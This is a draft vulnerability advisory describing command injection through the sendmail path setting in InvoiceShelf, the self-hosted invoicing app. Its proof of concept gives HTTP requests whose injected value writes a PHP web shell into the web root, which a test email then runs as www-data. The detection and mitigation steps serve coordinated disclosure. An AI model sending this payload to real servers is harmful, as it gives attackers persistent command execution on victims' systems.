---
post: invoiceshelf-sendmail-path-rce
advisory_id: NBS-2026-XXXX  # fill before submitting to the company blog
---

- **Title**: OS Command Injection via mail_sendmail_path in the mail configuration
- **Product**: InvoiceShelf
- **Vulnerable Version**: 2.4.3 and earlier; 3.0.0-alpha.1 to 3.0.0-alpha.3
- **Fixed Version**: 2.4.4; 3.0.0-alpha.4
- **CVE ID**: CVE-XXXX-XXXXXX
- **Advisory**: [GHSA-gx2q-g65f-v6c6](https://github.com/InvoiceShelf/InvoiceShelf/security/advisories/GHSA-gx2q-g65f-v6c6)
- **Homepage**: <https://invoiceshelf.com>
- **Date of Discovery**: 2026-06-11
- **Author**: Adnin Ali

## Vendor/Product Description

InvoiceShelf is an open-source, self-hosted invoicing application for freelancers and small
businesses. It is built on the Laravel framework and handles customers, invoices, estimates,
payments and expenses.

Source: <https://github.com/InvoiceShelf/InvoiceShelf>

## Vulnerability Overview

InvoiceShelf allows an administrator to choose `sendmail` as the mail driver and to set the
command used to start sendmail. We found that this value is validated only as a string. It is stored
in the database, loaded into Laravel's mail configuration on every boot, and executed through a
shell when an email is sent, so anything after a `;` runs as a separate command.

A user with the `manage email config` ability, normally a company administrator, is required to
exploit this vulnerability. The injected command runs as the web server user whenever the
application sends an email, and it remains stored until the setting is changed. The issue is fixed
in InvoiceShelf 2.4.4 and 3.0.0-alpha.4.

## Technical Details

Sendmail is a classic Unix mail program. Applications that use it start the binary as a separate
process and write the message to it, so the configured value is a command line rather than a plain
file path. Let us take a closer look at how InvoiceShelf validates and uses that command line.

The request validation for the sendmail driver accepts any string:

`app/Http/Requests/MailEnvironmentRequest.php#L143-L146`

```php
case 'sendmail':
    return [
        'mail_sendmail_path' => [
            'nullable',
            'string',
        ],
        // ...
    ];
```

At boot, the stored value becomes the sendmail command:

`app/Providers/AppConfigProvider.php#L97`

```php
case 'sendmail':
    Config::set('mail.mailers.sendmail.path',
        $mailSettings['mail_sendmail_path'] ?? '/usr/sbin/sendmail -bs -i'
    );
```

Laravel sends mail through Symfony Mailer, whose `SendmailTransport` starts this command with
`proc_open()`. Basically, when `proc_open()` receives a string instead of an array of arguments, PHP
runs it through `/bin/sh -c`, so shell separators such as `;`, `&&`, `|` and `$()` are interpreted.

## Proof of Concept

As a company administrator, save a sendmail path with a second command after `;`. This one writes a
small PHP file into the public web root:

```http
POST /api/v1/mail/config HTTP/1.1
Host: <target>
Cookie: <administrator session>
X-XSRF-TOKEN: <token>
company: 1
Content-Type: application/json

{
  "mail_driver": "sendmail",
  "mail_sendmail_path": "/usr/sbin/sendmail -bs -i; echo '<?php system($_GET[\"cmd\"]); ?>' > /var/www/html/public/rce.php #",
  "from_name": "InvoiceShelf",
  "from_mail": "noreply@test.local"
}
```

![The stored mail configuration with the injected command, and the success response](01-stored-payload.png){: width="2840" height="470" }
_Figure 1: The application saves the sendmail path with the injected command_

Then send a test email. The mail transport starts the stored command. The response is a `500`
because the "sendmail" process closed early, and its message quotes the exact command that ran:

```http
POST /api/v1/mail/test HTTP/1.1
Host: <target>
Cookie: <administrator session>
X-XSRF-TOKEN: <token>
company: 1
Content-Type: application/json

{"to":"t@t.local","subject":"test","message":"test"}
```

![The test-mail request and the 500 error naming the command that ran](02-test-mail-trigger.png){: width="2846" height="362" }
_Figure 2: Sending a test email runs the stored command_

The planted file now runs commands as the web server user:

![rce.php?cmd=id returning uid=82(www-data)](03-uid-www-data.png){: width="1771" height="256" }
_Figure 3: The command output, uid=82(www-data)_

![InvoiceShelf Settings, Update App, showing current version 2.3.3](04-version.png){: width="2880" height="1180" }
_Figure 4: The affected version as installed_

## Detection

The command stays in the settings table until someone changes it. A legitimate sendmail path is a
binary with a few flags. Any `;`, `&&`, `|`, `$(` or backtick in it means the field was abused:

```sql
SELECT * FROM settings WHERE option = 'mail_sendmail_path';
```

Also check the web root for PHP files the application did not ship.

## Mitigation

At this time, the vulnerability has been addressed in InvoiceShelf 2.4.4 and 3.0.0-alpha.4. Users
are advised to upgrade to these versions or newer.

Until the upgrade is possible, use the SMTP driver instead of sendmail and review the stored
sendmail path with the query above.

## Conclusion

A setting that holds a command line needs to be treated as one. We would like to thank Darko
Gjorgjijoski for coordinating the advisory and the InvoiceShelf maintainers for the fix.

## Vendor Contact Timeline

- 2026-06-11: Confirmed in a local lab
- 2026-06-12: Reported to the maintainers through a GitHub private advisory
- 2026-09-23: GHSA-gx2q-g65f-v6c6 published; fixed in 2.4.4 and 3.0.0-alpha.4

## References

- <https://github.com/InvoiceShelf/InvoiceShelf/security/advisories/GHSA-gx2q-g65f-v6c6>
- <https://github.com/InvoiceShelf/InvoiceShelf>
